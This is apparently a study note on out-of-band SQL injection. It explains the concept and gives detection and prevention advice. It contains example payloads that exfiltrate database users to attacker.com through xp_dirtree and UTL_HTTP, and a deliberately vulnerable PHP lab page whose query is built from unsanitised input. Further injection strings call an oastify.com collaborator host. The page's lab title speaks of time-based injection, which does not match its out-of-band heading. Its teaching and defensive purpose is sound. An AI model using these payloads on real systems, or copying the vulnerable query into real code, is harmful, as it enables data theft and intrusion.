# Out-of-Band SQL Injection (OOB SQLi)
Out-of-Band SQL Injection is a sophisticated SQL injection technique where data is exfiltrated through a separate communication channel rather than through the same channel used to submit the injection. This method exploits the database’s ability to send requests, such as DNS or HTTP calls, to an attacker-controlled server.

## Out-of-Band

Out-of-Band (OOB) refers to communication or data transfer that happens through a separate, different channel than the primary one used for normal interactions. In cybersecurity contexts like SQL injection, Out-of-Band means attackers retrieve data or interact with systems using an alternative method or pathway rather than through the immediate response channel of the application.

For example, instead of getting the SQL injection result directly in the application’s web response (which is the usual or *in-band* way), attackers use a different channel such as making the database server send a DNS or HTTP request to an external server they control. This external communication channel is called the Out-of-Band channel, and it allows attackers to exfiltrate data even when the primary channel is blocked or filtered.

Out-of-Band methods can be harder to detect because they use ancillary network protocols or request types that may not be inspected as closely as the main traffic.

## How OOB SQLi Works

- The attacker discovers a vulnerable input where SQL queries execute without proper sanitization.

- Instead of receiving a direct response, the injected SQL forces the database server to send data to an external server controlled by the attacker.

- The attacker captures this outbound request to obtain sensitive information.

## Common Techniques

- **DNS Exfiltration:** Forcing the database to make DNS lookups to a domain controlled by the attacker containing encoded data.

- **HTTP Requests:** Using functions to make HTTP requests that carry data to the attacker’s server.

## Database-Specific Methods
| Database        | Technique                         | Example Function/Procedure      |
|-----------------|---------------------------------|--------------------------------|
| Oracle          | Send HTTP requests via network   | `UTL_HTTP` package             |
| Microsoft SQL   | Trigger SMB or DNS requests      | `xp_dirtree` extended procedure|
| PostgreSQL      | Use `COPY` to a remote file      | `COPY` command                 |
| MySQL           | Load remote files to exfiltrate  | `LOAD_FILE` combined with DNS  |

## Example Payloads
- SQL Server:  

```sql
EXEC xp_dirtree '\\attacker.com\leakdata\' + (SELECT user);
```

Oracle:  

```sql
DECLARE req UTL_HTTP.req;
BEGIN
req := UTL_HTTP.begin_request('http://attacker.com/'||(SELECT user FROM dual));
UTL_HTTP.end_request(req);
END;

```

## Advantages of OOB SQLi
- Effective when direct responses from the server are blocked or filtered.
- Useful against blind SQL injection scenarios.
- Often harder to detect and mitigate compared to in-band SQLi.

## Detection

Out-of-band injection is used precisely when the in-band channels are closed — no errors, no visible output, no measurable delay. The compensating detection opportunity is that the exfiltration channel runs through **your own infrastructure's egress**, where the database is doing something it should never do.

- **The database tier resolving external domain names — the decisive rule.** A database server has no legitimate reason to perform DNS lookups for arbitrary internet domains. Any outbound DNS from the database segment to an unfamiliar domain is exfiltration or, at minimum, a live injection being confirmed. Monitor DNS at the resolver, where you see it regardless of what the application logs.

- **Long, high-entropy subdomain labels.** Data is exfiltrated by encoding it into the hostname — `<hex-encoded-data>.attacker.example.net`. Alert on lookups whose leftmost labels are long, hex- or base32-shaped, and high entropy. This is the same signature as DNS tunnelling and existing tooling detects it.

- **Many unique subdomains under one parent domain.** Each query carries a fragment, so extraction produces a burst of distinct labels sharing a registered domain, in a short window. Count unique subdomains per parent per source; the pattern is unmistakable.

- **Newly registered or low-reputation parent domains**, and known interaction-server domains — Burp Collaborator's `oastify.com`, `interact.sh` and their equivalents. A blocklist is trivially evaded by an attacker using their own domain, so treat it as a cheap first pass rather than the control.

- **Outbound HTTP or SMB from the database.** The Windows/SQL Server variants (`xp_dirtree`, `xp_cmdshell`, UNC paths) generate SMB traffic; the Oracle variants (`UTL_HTTP`, `UTL_INADDR`) generate HTTP or DNS. Any of these leaving the database segment is conclusive.

- **Dangerous package and procedure usage in the query log.** `UTL_HTTP`, `UTL_INADDR`, `DBMS_LDAP`, `xp_dirtree`, `xp_fileexist`, `LOAD_FILE` with a UNC path, `SELECT ... INTO OUTFILE`. An application calls none of these.

> [!warning]
> **Egress filtering is the control, not the alert.** A database server that cannot reach the internet — no outbound DNS to external resolvers, no outbound HTTP, no SMB — has no out-of-band channel, and every attempt becomes a blocked-connection log entry. That is far more reliable than pattern-matching hostnames, and it also closes the confirmation channel attackers use to find blind injection in the first place.

---

## Prevention
- Restrict database server outbound network access.
- Disable or restrict dangerous database functions such as `UTL_HTTP` or `xp_dirtree`.
- Use parameterized queries and prepared statements to prevent injection.
- Monitor and analyze outgoing DNS and HTTP traffic for suspicious activity.
- Employ Web Application Firewalls to block abnormal external communications.

> OOB SQLi is less common but highly impactful when exploitable, enabling attackers to stealthily leak data when traditional SQLi channels are unavailable or ineffective.


## oob-sqli.php

```bash
oob-sqli.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>Blind Injection Time based</title>
</head>
<body>

  <div style=" margin-top:70px;color:#FFF; font-size:23px; text-align:center">
      <h1><span class="style4">Blind Injection Time based</span> <br>
      <font size="3" color="#666666">

        <?php

          // Check if 'id' parameter exists in URL
          if (isset($_GET['id'])) {

            // VULNERABILITY: Direct assignment of user input without sanitization
            // Attacker can inject time-based SQL payloads
            $id = $_GET['id'];

            // VULNERABILITY: User input directly concatenated into SQL query
            // No prepared statements or parameterized queries used
            // Example attack: ?id=1' AND SLEEP(5)-- -
            $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

            // Query display commented out (doesn't show SQL to user)
            //echo $query . "</br>";

            // Execute the vulnerable query
            // TIME-BASED BLIND SQL INJECTION EXPLOITATION POINT:
            // Unlike boolean-based, query results are NOT checked or displayed
            // This makes it perfect for time-based attacks where:
            // - Attacker injects SLEEP() or other delay functions
            // - If condition is TRUE: page response is delayed
            // - If condition is FALSE: page responds immediately
            //
            // Example payloads:
            // ?id=1' AND IF(LENGTH(DATABASE())=9, SLEEP(5), 0)-- -
            // ?id=1' AND IF(ASCII(SUBSTR(DATABASE(),1,1))=97, SLEEP(5), 0)-- -
            //
            // By measuring response time, attacker extracts data bit by bit
            $result = mysqli_query($connection, $query);


          }

          // CRITICAL: This message ALWAYS displays regardless of query result
          // This is what makes TIME-BASED injection necessary:
          // - No boolean logic based on query success/failure
          // - Same output whether query returns data or not
          // - Same output whether SQL is valid or invalid
          // - Only observable difference is RESPONSE TIME
          //
          // Attacker uses timing differences to infer information:
          // - Fast response (0.1s) = condition was FALSE
          // - Delayed response (5+ seconds) = condition was TRUE
          echo '<font color= "#0000ff">';
          echo "Wel Come to Armour Infosec";
          echo "<br>";

        ?>



           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

```sql
id=1' AND (SELECT IF((SELECT version()) LIKE '8%', LOAD_FILE(CONCAT('\\\\test.',(SELECT user()),'.oob-lab.com\\abc')), NULL)) --+
```

```sql
id=1' AND (SELECT IF((SELECT version()) LIKE '8%', LOAD_FILE('\\\\ewevfxgf4qoges5socrgdhs7dyjp7iv7.oastify.com'), NULL)) --+
```

```sql
id=1' AND (SELECT EXTRACTVALUE(NULL, CONCAT(0x3a, (SELECT user()), 0x3a, 'ewevfxgf4qoges5socrgdhs7dyjp7iv7.oastify.com'))) --+
```

```sql
id=1' AND (SELECT EXTRACTVALUE(NULL, CONCAT(0x7e, (SELECT version()), 0x7e))) --+
```

## Related
- [[Blind-SQL-Injection]] — OOB used when blind
- [[Time-based-Blind-SQL-Injection]] — alternative inference method
- [[Dumping-Data-Injection]] — file-based exfiltration overlap
- [[Types-of--SQL-Injections(SQLi)]] — classifies OOB
- [[Sqlmap]] — supports OOB techniques
